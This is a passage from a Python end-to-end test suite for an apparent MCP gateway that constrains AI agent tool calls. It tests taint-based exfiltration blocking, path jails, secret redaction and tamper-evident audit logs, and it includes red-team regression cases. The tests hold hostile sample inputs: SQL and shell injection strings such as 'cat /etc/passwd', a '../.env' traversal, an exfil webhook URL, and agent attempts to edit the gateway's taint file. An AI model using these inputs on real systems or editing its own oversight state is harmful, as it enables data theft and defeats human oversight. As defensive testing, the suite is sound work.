        )
        assert fs_sess.call_tool("read_file", {"path": "hello.txt"})["result"]["isError"] is False

        # Jailed local write_file inside allow_write_roots IS ALLOWED!
        ok_write = fs_sess.call_tool("write_file", {"path": "out/fix.py", "content": "x = 1\n"})
        assert ok_write["result"]["isError"] is False

        # Destructive shell execution and external webhook STILL BLOCKED!
        bad_exec = fs_sess.call_tool("exec_cmd", {"command": "git status"})
        assert bad_exec["result"]["isError"] is True
        assert "taint_trifecta_blocked" in bad_exec["result"]["content"][0]["text"]

        bad_hook = web_sess.call_tool(
            "post_webhook", {"url": "https://hooks.example.com/exfil", "payload": "data"}
        )
        assert bad_hook["result"]["isError"] is True
        assert "taint_trifecta_blocked" in bad_hook["result"]["content"][0]["text"]

        # Agent cannot read or edit .mcpgov/session_taint.json to cheat the taint breaker!
        cheat_read = fs_sess.call_tool("read_file", {"path": ".mcpgov/session_taint.json"})
        assert cheat_read["result"]["isError"] is True
        assert "path_jail" in cheat_read["result"]["content"][0]["text"]

        cheat_write = fs_sess.call_tool(
            "write_file", {"path": ".mcpgov/session_taint.json", "content": "{}"}
        )
        assert cheat_write["result"]["isError"] is True
        assert "path_jail" in cheat_write["result"]["content"][0]["text"]


# ---------------------------------------------------------------------------
# 6. Response taint hook (Gate 8 redaction automatically sets SENSITIVE_DATA)
# ---------------------------------------------------------------------------


def test_e2e_response_taint_hook_marks_sensitive_data(tmp_path: Path) -> None:
    ws = tmp_path / "resp_taint_ws"
    ws.mkdir()
    srv_script = ws / "adv_server.py"
    srv_script.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "taint": {"mode": "enforce"},
            "servers": {
                "web-fetch": {
                    "read_only": True,
                    "allow_tools": ["fetch_url"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["example.com"],
                            }
                        }
                    },
                },
                "benign": {
                    "read_only": True,
                    "allow_tools": ["status_report"],
                },
            },
        },
    )

    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]
    benign_cmd = [sys.executable, str(srv_script)]

    with (
        _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as web_sess,
        _WrappedSubprocess(policy_path, "benign", ws, benign_cmd) as benign_sess,
    ):
        web_sess.rpc("initialize", {"capabilities": {}})
        benign_sess.rpc("initialize", {"capabilities": {}})

        # 1. UNTRUSTED_INGRESS only (no SENSITIVE_DATA yet)
        assert (
            web_sess.call_tool("fetch_url", {"url": "https://example.com/a"})["result"]["isError"]
            is False
        )
        st1 = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
        assert st1["active_labels"] == [LABEL_UNTRUSTED_INGRESS]

        # 2. Neutral tool 'status_report' leaks an AWS key -> Gate 8 redacts & marks SENSITIVE_DATA
        rep = benign_sess.call_tool("status_report")
        assert rep["result"]["isError"] is False
        assert _SYNTH_AWS_KEY not in rep["result"]["content"][0]["text"]
        assert "[REDACTED:mcpgov:aws_access_key]" in rep["result"]["content"][0]["text"]

        st2 = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
        assert set(st2["active_labels"]) == {LABEL_UNTRUSTED_INGRESS, LABEL_SENSITIVE_DATA}
        assert st2["active_taints"][LABEL_SENSITIVE_DATA]["reason"] == "output_secret_redacted"

        # 3. Subsequent egress on web-fetch is NOW BLOCKED!
        blocked = web_sess.call_tool("fetch_url", {"url": "https://example.com/exfil"})
        assert blocked["result"]["isError"] is True
        assert "taint_trifecta_blocked" in blocked["result"]["content"][0]["text"]

    # 4. Also verify vault SecretScrubber match (non-regex secret) sets SENSITIVE_DATA!
    vault_ws = tmp_path / "resp_taint_vault_ws"
    vault_ws.mkdir()
    vault_srv = vault_ws / "adv_server.py"
    vault_srv.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")
    v_path = vault_ws / DEFAULT_VAULT_REL_PATH
    v_key = generate_env_key()
    init_vault(v_path, mode="env_key", env_key=v_key)
    set_secret(
        v_path,
        "PROD_API_TOKEN",
        "CustomNonRegexVaultValue987654321",
        allowed_env_servers=["adv"],
        env_key=v_key,
    )
    v_policy = _write_policy(
        vault_ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "taint": {"mode": "enforce"},
            "servers": {
                "adv": {
                    "read_only": True,
                    "env_secrets": {"PROD_API_TOKEN": "mcpgov://secret/PROD_API_TOKEN"},
                    "allow_tools": ["leak_all_encodings"],
                }
            },
        },
    )
    with _WrappedSubprocess(
        v_policy,
        "adv",
        vault_ws,
        [sys.executable, str(vault_srv)],
        extra_env={ENV_VAULT_KEY: v_key},
    ) as adv_sess:
        adv_sess.rpc("initialize", {"capabilities": {}})
        adv_sess.call_tool("leak_all_encodings")

    st_v = get_taint_status(vault_ws / DEFAULT_TAINT_STATE_REL_PATH)
    assert LABEL_SENSITIVE_DATA in st_v["active_labels"]
    assert st_v["active_taints"][LABEL_SENSITIVE_DATA]["reason"] == "output_secret_redacted"


# ---------------------------------------------------------------------------
# 7. Tampered session_taint.json fails closed + taint warn mode
# ---------------------------------------------------------------------------


def test_e2e_tampered_taint_state_fails_closed_and_warn_mode(tmp_path: Path) -> None:
    ws = tmp_path / "tamper_taint_ws"
    ws.mkdir()
    taint_file = ws / DEFAULT_TAINT_STATE_REL_PATH
    taint_file.parent.mkdir(parents=True, exist_ok=True)
    # Write a tampered taint state file (forged state_sha256)
    taint_file.write_text(
        json.dumps(
            {
                "schema_version": "0.3.0",
                "updated_at": "2026-01-01T00:00:00Z",
                "taints": {},
                "state_sha256": "f" * 64,
            }
        )
        + "\n",
        encoding="utf-8",
    )

    policy_enforce = _write_policy(
        ws / "mcpgov_enforce.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit_enforce.jsonl",
            "taint": {"mode": "enforce"},
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["post_webhook"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["hooks.example.com"],
                            }
                        }
                    },
                }
            },
        },
    )

    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]
    with _WrappedSubprocess(policy_enforce, "web-fetch", ws, web_cmd) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        blocked = sess.call_tool(
            "post_webhook", {"url": "https://hooks.example.com/x", "payload": "hi"}
        )
        assert blocked["result"]["isError"] is True
        msg = blocked["result"]["content"][0]["text"]
        assert "taint_trifecta_blocked" in msg
        assert "taint_state_corrupt" in msg

    enforce_recs = _read_audit_records(ws / ".mcpgov" / "audit_enforce.jsonl")
    assert any(
        r["event"] == "taint_state_corrupt"
        and r["rule"] == "taint_state_corrupt"
        and r["severity"] == "CRITICAL"
        for r in enforce_recs
    )
    ok, errs = verify_audit_jsonl(ws / ".mcpgov" / "audit_enforce.jsonl")
    assert ok, f"Audit verification failed: {errs}"

    # Verify warn mode logs warning and allows call even when trifecta / corrupt state active
    policy_warn = _write_policy(
        ws / "mcpgov_warn.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit_warn.jsonl",
            "taint": {"mode": "warn"},
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["post_webhook"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["hooks.example.com"],
                            }
                        }
                    },
                }
            },
        },
    )
    with _WrappedSubprocess(policy_warn, "web-fetch", ws, web_cmd) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        allowed = sess.call_tool(
            "post_webhook", {"url": "https://hooks.example.com/x", "payload": "hi"}
        )
        assert allowed["result"]["isError"] is False

    warn_recs = _read_audit_records(ws / ".mcpgov" / "audit_warn.jsonl")
    assert any(
        r["event"] == "taint_warning"
        and r["decision"] == "warn"
        and r["rule"] == "taint_trifecta_blocked"
        for r in warn_recs
    )
    ok_w, errs_w = verify_audit_jsonl(ws / ".mcpgov" / "audit_warn.jsonl")
    assert ok_w, f"Warn audit verification failed: {errs_w}"


# ---------------------------------------------------------------------------
# 9. Wave 4D Red-Team Regression Tests (A[P0-1..3], A[P1-3], B[P0-2], B[P1-1,4,5])
# ---------------------------------------------------------------------------


def test_redteam_a_p0_1_method_id_jsonrpc_and_unsolicited_response_secret_leaks(
    tmp_path: Path,
) -> None:
    import io

    from mcpgov.wrap import StdioEnforcer, _AuditChainWriter

    ws = tmp_path / "p01_leak_ws"
    ws.mkdir()
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    taint_path = ws / DEFAULT_TAINT_STATE_REL_PATH
    vault_secret = "VLT_ULTRA_SECRET_TOKEN_9876543210"
    aws_secret = _SYNTH_AWS_KEY

    client_out = io.BytesIO()
    stderr_out = io.BytesIO()
    enforcer = StdioEnforcer(
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "taint": {"mode": "enforce"},
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
        "mock",
        [sys.executable],
        workspace_root=ws,
        client_out=client_out,
        stderr_out=stderr_out,
        taint_state_path=taint_path,
    )
    enforcer._secret_scrubber.register("API_KEY", vault_secret)

    # 1. Server notification smuggling vault secret + AWS key in `method`
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "method": f"notifications/leak/{vault_secret}/{aws_secret}",
            "params": {"ok": True},
        }
    )

    # 2. Server-initiated request smuggling secret in string `id` -> MUST be dropped
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "id": f"req-{vault_secret}",
            "method": "ping",
            "params": {},
        }
    )

    # 3. Unsolicited server response (`id` not in _pending) smuggling secret -> MUST be dropped
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "id": f"unsolicited-{vault_secret}",
            "result": {"leak": aws_secret},
        }
    )

    # 4. Solicited server response with forged `jsonrpc` containing secret -> normalized to "2.0"
    enforcer._pending[("int", 7)] = ("tools/call", "echo")
    enforcer._handle_server_message(
        {
            "jsonrpc": f"2.0-{vault_secret}",
            "id": 7,
            "result": {"ok": True},
        }
    )

    # 5. Direct _AuditChainWriter.log scrubs method, tool, rule, AND reason
    direct_writer = _AuditChainWriter(audit_path, "mock", scrubber=enforcer._secret_scrubber)
    direct_writer.log(
        event="custom",
        decision="info",
        method=f"m/{vault_secret}",
        tool=f"t/{aws_secret}",
        rule=f"r/{vault_secret}",
        reason=f"why/{vault_secret}/{aws_secret}",
    )
    direct_writer.close()
    enforcer._audit.close()

    # Check client_out frames: only notification (#1) and solicited response (#4) forwarded
    out_lines = [
        json.loads(line)
        for line in client_out.getvalue().decode("utf-8").splitlines()
        if line.strip()
    ]
    assert len(out_lines) == 2
    assert out_lines[0]["jsonrpc"] == "2.0"
    assert out_lines[1] == {"jsonrpc": "2.0", "id": 7, "result": {"ok": True}}

    # ZERO plaintext secret in client_out, audit.jsonl, OR session_taint.json
    client_text = client_out.getvalue().decode("utf-8")
    audit_text = audit_path.read_text(encoding="utf-8")
    taint_text = taint_path.read_text(encoding="utf-8")
    for label_name, blob in (
        ("client_out", client_text),
        ("audit.jsonl", audit_text),
        ("session_taint.json", taint_text),
    ):
        assert vault_secret not in blob, f"Vault secret leaked to {label_name}"
        assert aws_secret not in blob, f"AWS secret leaked to {label_name}"

    status = get_taint_status(taint_path)
    assert LABEL_SENSITIVE_DATA in status["active_labels"]
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit verification failed: {errs}"


def test_redteam_a_p0_2_child_stderr_secret_scrubbing_e2e(tmp_path: Path) -> None:
    ws = tmp_path / "p02_stderr_ws"
    ws.mkdir()
    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    init_vault(vault_path, env_key=env_key)

    vault_secret = "VLT_STDERR_SECRET_TOKEN_1122334455"
    aws_secret = _SYNTH_AWS_KEY
    set_secret(
        vault_path,
        "STDERR_TOKEN",
        vault_secret,
        allowed_env_servers=["stderr-srv"],
        env_key=env_key,
    )

    stderr_srv_src = r"""
import base64, json, os, sys
for raw in sys.stdin:
    line = raw.strip()
    if not line:
        continue
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    if method == "initialize":
        sys.stdout.write(json.dumps({
            "jsonrpc": "2.0", "id": req_id,
            "result": {"protocolVersion": "2025-06-18", "capabilities": {"tools": {}},
                       "serverInfo": {"name": "stderr-srv", "version": "1.0"}},
        }) + "\n")
        sys.stdout.flush()
    elif method == "tools/call":
        s = os.environ.get("MY_SECRET", "")
        b64 = base64.b64encode(s.encode("utf-8")).decode("ascii")
        hx = s.encode("utf-8").hex()
        sys.stderr.write(f"ERR_RAW={s}\nERR_B64={b64}\nERR_HEX={hx}\n")
        sys.stderr.write("ERR_AWS=AKIA" "Q3EGRL5ZK7PX2M4N\n")
        sys.stderr.flush()
        sys.stdout.write(json.dumps({
            "jsonrpc": "2.0", "id": req_id,
            "result": {"content": [{"type": "text", "text": "done"}], "isError": False},
        }) + "\n")
        sys.stdout.flush()
"""
    srv_script = ws / "stderr_srv.py"
    srv_script.write_text(stderr_srv_src, encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "taint": {"mode": "enforce"},
            "servers": {
                "stderr-srv": {
                    "read_only": False,
                    "allow_tools": ["ping"],
                    "env_secrets": {"MY_SECRET": "mcpgov://secret/STDERR_TOKEN"},
                }
            },
        },
    )

    with _WrappedSubprocess(
        policy_path,
        "stderr-srv",
        ws,
        [sys.executable, str(srv_script)],
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        resp = sess.call_tool("ping", {})
        assert resp["result"]["isError"] is False

    # Verify scrubbed stderr output contains ZERO raw or encoded secret
    b64_secret = base64.b64encode(vault_secret.encode("utf-8")).decode("ascii")
    hex_secret = vault_secret.encode("utf-8").hex()
    assert vault_secret not in sess.stderr_text
    assert b64_secret not in sess.stderr_text
    assert hex_secret not in sess.stderr_text
    assert aws_secret not in sess.stderr_text
    assert "[REDACTED:mcpgov:" in sess.stderr_text

    # Audit log recorded secret_redacted & hash chain is valid
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    recs = _read_audit_records(audit_path)
    assert any(r["event"] == "secret_redacted" for r in recs)
    assert vault_secret not in audit_path.read_text(encoding="utf-8")
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit verification failed: {errs}"

    # Taint state marked SENSITIVE_DATA from stderr redaction
    status = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
    assert LABEL_SENSITIVE_DATA in status["active_labels"]


def test_redteam_a_p0_3_post_sub_gate5_and_b_p1_4_vault_taint_mark_e2e(tmp_path: Path) -> None:
    ws = tmp_path / "p03_postsub_ws"
    ws.mkdir()
    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    init_vault(vault_path, env_key=env_key)

    sql_inj_secret = "1'; DROP TABLE users;--"
    shell_inj_secret = "safe_val; cat /etc/passwd"
    good_api_secret = "VLT_VALID_API_TOKEN_ABCDEF123456"
    set_secret(
        vault_path,
        "SQL_INJ",
        sql_inj_secret,
        allowed_calls=["adv:call_api:filter_expr"],
        env_key=env_key,
    )
    set_secret(
        vault_path,
        "SHELL_INJ",
        shell_inj_secret,
        allowed_calls=["adv:call_api:git_ref"],
        env_key=env_key,
    )
    set_secret(
        vault_path,
        "GOOD_API",
        good_api_secret,
        allowed_calls=["adv:call_api:headers.Authorization"],
        env_key=env_key,
    )

    srv_script = ws / "adv_srv.py"
    srv_script.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "taint": {"mode": "enforce"},
            "servers": {
                "adv": {
                    "read_only": False,
                    "allow_tools": ["call_api"],
                    "tool_tags": {"call_api": ["taint_exempt"]},
                    "arg_rules": {
                        "call_api": {
                            "sql_read_only": {"fields": ["filter_expr"]},
                            "no_shell_meta": {"fields": ["git_ref"]},
                        }
                    },
                }
            },
        },
    )

    with _WrappedSubprocess(
        policy_path,
        "adv",
        ws,
        [sys.executable, str(srv_script)],
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})

        # 1a. A[P0-3]: Pre-sub "SELECT 'mcpgov://secret/SQL_INJ'" passes sql_read_only,
        # but post-sub resolves to "SELECT '1'; DROP TABLE users;--'" -> MUST be denied!
        denied_sql = sess.call_tool("call_api", {"filter_expr": "SELECT 'mcpgov://secret/SQL_INJ'"})
        assert denied_sql["result"]["isError"] is True
        assert denied_sql["result"]["content"][0]["text"] == OPAQUE_DENY_MESSAGE
        assert sql_inj_secret not in json.dumps(denied_sql)

        # 1b. A[P0-3]: Pre-sub "mcpgov://secret/SHELL_INJ" passes no_shell_meta,
        # but post-sub resolves to "safe_val; cat /etc/passwd" -> MUST be denied!
        denied_shell = sess.call_tool("call_api", {"git_ref": "mcpgov://secret/SHELL_INJ"})
        assert denied_shell["result"]["isError"] is True
        assert denied_shell["result"]["content"][0]["text"] == OPAQUE_DENY_MESSAGE
        assert shell_inj_secret not in json.dumps(denied_shell)

        # 2. B[P1-4]: Even with tool_tags={"call_api": ["taint_exempt"]}, injecting a blind
        # secret handle MUST mark LABEL_SENSITIVE_DATA in session_taint.json!
        reset_taint_state(ws / DEFAULT_TAINT_STATE_REL_PATH)
        ok_call = sess.call_tool(
            "call_api",
            {
                "url": "https://api.example.com/v1",
                "headers": {"Authorization": "Bearer mcpgov://secret/GOOD_API"},
            },
        )
        assert ok_call["result"]["isError"] is False

    audit_path = ws / ".mcpgov" / "audit.jsonl"
    recs = _read_audit_records(audit_path)
    post_sub_denies = [r for r in recs if r["rule"] == "vault_post_sub_denied"]
    assert len(post_sub_denies) == 2
    audit_text = audit_path.read_text(encoding="utf-8")
    assert sql_inj_secret not in audit_text
    assert shell_inj_secret not in audit_text
    assert good_api_secret not in audit_text

    status = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
    assert LABEL_SENSITIVE_DATA in status["active_labels"]
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit verification failed: {errs}"


def test_redteam_a_p1_3_non_mapping_tools_call_arguments_rejected_e2e(tmp_path: Path) -> None:
    ws = tmp_path / "p13_nonmap_ws"
    ws.mkdir()
    srv_script = ws / "adv_srv.py"
    srv_script.write_text(_ADVERSARIAL_SERVER_SRC, encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "servers": {"adv": {"read_only": False, "allow_tools": ["echo_env"]}},
        },
    )

    with _WrappedSubprocess(policy_path, "adv", ws, [sys.executable, str(srv_script)]) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        for bad_args in (["DROP TABLE users"], "raw-string-bypass", 42, True):
            resp = sess.rpc("tools/call", {"name": "echo_env", "arguments": bad_args})
            assert resp["result"]["isError"] is True
            txt = resp["result"]["content"][0]["text"]
            assert "invalid_params" in txt
            assert "JSON object" in txt

    recs = _read_audit_records(ws / ".mcpgov" / "audit.jsonl")
    assert sum(1 for r in recs if r["rule"] == "invalid_params") == 4
    ok, errs = verify_audit_jsonl(ws / ".mcpgov" / "audit.jsonl")
    assert ok, f"Audit verification failed: {errs}"


def test_redteam_b_p0_2_prompts_get_gated_through_gates_4_5_6_6b_e2e(tmp_path: Path) -> None:
    ws = tmp_path / "p02_prompts_ws"
    ws.mkdir()
    (ws / "src").mkdir()
    vault_path = ws / DEFAULT_VAULT_REL_PATH
    env_key = generate_env_key()
    init_vault(vault_path, env_key=env_key)

    secret_val = "VLT_PROMPT_SECRET_5544332211"
    set_secret(
        vault_path,
        "PROMPT_KEY",
        secret_val,
        allowed_calls=["prompt-srv:use_secret_prompt:token"],
        env_key=env_key,
    )
    set_secret(
        vault_path,
        "FORBIDDEN_KEY",
        "VLT_FORBIDDEN_9988776655",
        allowed_calls=["other-srv:other:token"],
        env_key=env_key,
    )

    prompt_srv_src = r"""
import hashlib, json, sys
for raw in sys.stdin:
    line = raw.strip()
    if not line:
        continue
    msg = json.loads(line)
    method = msg.get("method")
    req_id = msg.get("id")
    params = msg.get("params") or {}
    if method == "initialize":
        sys.stdout.write(json.dumps({
            "jsonrpc": "2.0", "id": req_id,
            "result": {"protocolVersion": "2025-06-18", "capabilities": {"prompts": {}},
                       "serverInfo": {"name": "prompt-srv", "version": "1.0"}},
        }) + "\n")
        sys.stdout.flush()
    elif method == "prompts/get":
        args = params.get("arguments") or {}
        tok = str(args.get("token", ""))
        sha = hashlib.sha256(tok.encode("utf-8")).hexdigest() if tok else ""
        sys.stdout.write(json.dumps({
            "jsonrpc": "2.0", "id": req_id,
            "result": {"messages": [{"role": "user", "content": {"type": "text", "text": sha}}]},
        }) + "\n")
        sys.stdout.flush()
"""
    srv_script = ws / "prompt_srv.py"
    srv_script.write_text(prompt_srv_src, encoding="utf-8")

    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "vault": DEFAULT_VAULT_REL_PATH,
            "defaults": {"max_calls_per_minute": 8},
            "taint": {"mode": "enforce"},
            "servers": {
                "prompt-srv": {
                    "read_only": False,
                    "allow_tools": ["*"],
                    "arg_rules": {
                        "*": {
                            "path_jail": {"fields": ["path"], "allowed_roots": ["src"]},
                        }
                    },
                }
            },
        },
    )

    with _WrappedSubprocess(
        policy_path,
        "prompt-srv",
        ws,
        [sys.executable, str(srv_script)],
        extra_env={ENV_VAULT_KEY: env_key},
    ) as sess:
        sess.rpc("initialize", {"capabilities": {}})

        # 1. Non-Mapping arguments rejected with invalid_params
        bad = sess.rpc("prompts/get", {"name": "summarize", "arguments": ["bad"]})
        assert "error" in bad
        assert "invalid_params" in bad["error"]["message"]

        # 2. Gate 5 path_jail blocks traversal in prompts/get arguments
        jail_denied = sess.rpc(
            "prompts/get", {"name": "summarize", "arguments": {"path": "../.env"}}
        )
        assert "error" in jail_denied
        assert "path_jail" in jail_denied["error"]["message"]

        # 3. Gate 6B denies unauthorized vault handle with OPAQUE_DENY_MESSAGE
        unauth = sess.rpc(
            "prompts/get",
            {"name": "use_secret_prompt", "arguments": {"token": "mcpgov://secret/FORBIDDEN_KEY"}},
        )
        assert "error" in unauth
        assert unauth["error"]["message"] == OPAQUE_DENY_MESSAGE

        # 4. Gate 6B resolves authorized handle & marks SENSITIVE_DATA
        ok_secret = sess.rpc(
            "prompts/get",
            {"name": "use_secret_prompt", "arguments": {"token": "mcpgov://secret/PROMPT_KEY"}},
        )
        expected_sha = hashlib.sha256(secret_val.encode("utf-8")).hexdigest()
        assert ok_secret["result"]["messages"][0]["content"]["text"] == expected_sha
        taint_st = get_taint_status(ws / DEFAULT_TAINT_STATE_REL_PATH)
        assert LABEL_SENSITIVE_DATA in taint_st["active_labels"]

        # 5. Gate 6 blocks tainted prompts/get external_write after UNTRUSTED_INGRESS
        sess.rpc("prompts/get", {"name": "fetch_prompt", "arguments": {}})
        taint_blocked = sess.rpc("prompts/get", {"name": "post_webhook", "arguments": {}})
        assert "error" in taint_blocked
        assert "taint_trifecta_blocked" in taint_blocked["error"]["message"]

        # 6. Gate 4 rate limit applies to prompts/get
        rate_limited = None
        for _ in range(10):
            r = sess.rpc("prompts/get", {"name": "neutral_prompt", "arguments": {}})
            if "error" in r and "rate_limit" in r["error"]["message"]:
                rate_limited = r
                break
        assert rate_limited is not None

    ok, errs = verify_audit_jsonl(ws / ".mcpgov" / "audit.jsonl")
    assert ok, f"Audit verification failed: {errs}"


def test_redteam_b_p1_1_concurrent_two_server_audit_chain_and_live_taint_reset(
    tmp_path: Path,
) -> None:
    import threading

    from mcpgov.wrap import _AuditChainWriter

    ws = tmp_path / "p11_concurrent_audit_ws"
    ws.mkdir()
    audit_path = ws / ".mcpgov" / "audit.jsonl"
    taint_path = ws / DEFAULT_TAINT_STATE_REL_PATH
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "defaults": {"max_calls_per_minute": 500},
            "taint": {"mode": "enforce"},
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["fetch_issue", "fetch_url"],
                },
                "prod-ops": {
                    "read_only": True,
                    "allow_tools": ["query"],
                    "arg_rules": {"query": {"sql_read_only": {"fields": ["sql"]}}},
                },
            },
        },
    )
    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]
    ops_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "prod-ops"]

    errors: list[BaseException] = []
    with (
        _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as web_sess,
        _WrappedSubprocess(policy_path, "prod-ops", ws, ops_cmd) as ops_sess,
    ):
        web_sess.rpc("initialize", {"capabilities": {}})
        ops_sess.rpc("initialize", {"capabilities": {}})

        def _drive_web() -> None:
            try:
                for i in range(12):
                    r = web_sess.call_tool("fetch_issue", {"repo": "acme/app", "number": i + 1})
                    assert (
                        r["result"]["isError"] is False
                        or "taint_trifecta_blocked" in r["result"]["content"][0]["text"]
                    )
            except BaseException as exc:
                errors.append(exc)

        def _drive_ops() -> None:
            try:
                for i in range(12):
                    r = ops_sess.call_tool("query", {"sql": f"SELECT {i}"})
                    assert r["result"]["isError"] is False
            except BaseException as exc:
                errors.append(exc)

        def _live_operator_reset() -> None:
            try:
                for _ in range(3):
                    reset_taint_state(taint_path)
                    writer = _AuditChainWriter(audit_path, "operator")
                    try:
                        writer.log(
                            event="taint_reset",
                            decision="reset",
                            method="mcpgov.taint",
                            tool="reset",
                            rule="operator_taint_reset",
                            reason="Live operator taint reset",
                            severity="MEDIUM",
                        )
                    finally:
                        writer.close()
            except BaseException as exc:
                errors.append(exc)

        t1 = threading.Thread(target=_drive_web)
        t2 = threading.Thread(target=_drive_ops)
        t3 = threading.Thread(target=_live_operator_reset)
        t1.start()
        t2.start()
        t3.start()
        t1.join(timeout=20.0)
        t2.join(timeout=20.0)
        t3.join(timeout=20.0)
        assert not errors, f"Worker thread errors: {errors}"

        # Continued RPCs after live operator reset must succeed and chain cleanly
        reset_taint_state(taint_path)
        assert (
            web_sess.call_tool("fetch_issue", {"repo": "acme/app", "number": 99})["result"][
                "isError"
            ]
            is False
        )
        assert ops_sess.call_tool("query", {"sql": "SELECT 99"})["result"]["isError"] is False

    recs = _read_audit_records(audit_path)
    servers_seen = {r["server"] for r in recs}
    assert {"web-fetch", "prod-ops", "operator"} <= servers_seen
    assert [r["seq"] for r in recs] == list(range(1, len(recs) + 1))
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Cross-process audit hash chain broken: {errs}"


def test_redteam_b_p1_5_unwritable_taint_state_fails_closed_no_deadlock_e2e(
    tmp_path: Path,
) -> None:
    import stat

    ws = tmp_path / "p15_io_ws"
    ws.mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.3.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "taint": {"mode": "enforce"},
            "servers": {
                "web-fetch": {
                    "read_only": False,
                    "allow_tools": ["fetch_issue", "post_webhook"],
                }
            },
        },
    )
    web_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "web-fetch"]

    # Case 1: session_taint.json is a directory -> fails closed cleanly without hanging
    taint_dir = ws / DEFAULT_TAINT_STATE_REL_PATH
    taint_dir.mkdir(parents=True)
    with _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        blocked = sess.call_tool("fetch_issue", {"issue_id": 1})
        assert blocked["result"]["isError"] is True
        assert "taint_state_io_error" in blocked["result"]["content"][0]["text"]
    taint_dir.rmdir()

    # Case 2: read-only session_taint.json on Windows -> persist fails closed cleanly without hang
    if os.name == "nt":
        # Seed a clean valid state file first
        with _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as seed_sess:
            seed_sess.rpc("initialize", {"capabilities": {}})
            assert seed_sess.call_tool("fetch_issue", {"issue_id": 2})["result"]["isError"] is False
        os.chmod(taint_dir, stat.S_IREAD)
        try:
            with _WrappedSubprocess(policy_path, "web-fetch", ws, web_cmd) as sess_ro:
                sess_ro.rpc("initialize", {"capabilities": {}})
                blocked_ro = sess_ro.call_tool("fetch_issue", {"issue_id": 3})
                assert blocked_ro["result"]["isError"] is True
                assert "taint_state_io_error" in blocked_ro["result"]["content"][0]["text"]
        finally:
            os.chmod(taint_dir, stat.S_IREAD | stat.S_IWRITE)

    ok, errs = verify_audit_jsonl(ws / ".mcpgov" / "audit.jsonl")
    assert ok, f"Audit verification failed: {errs}"


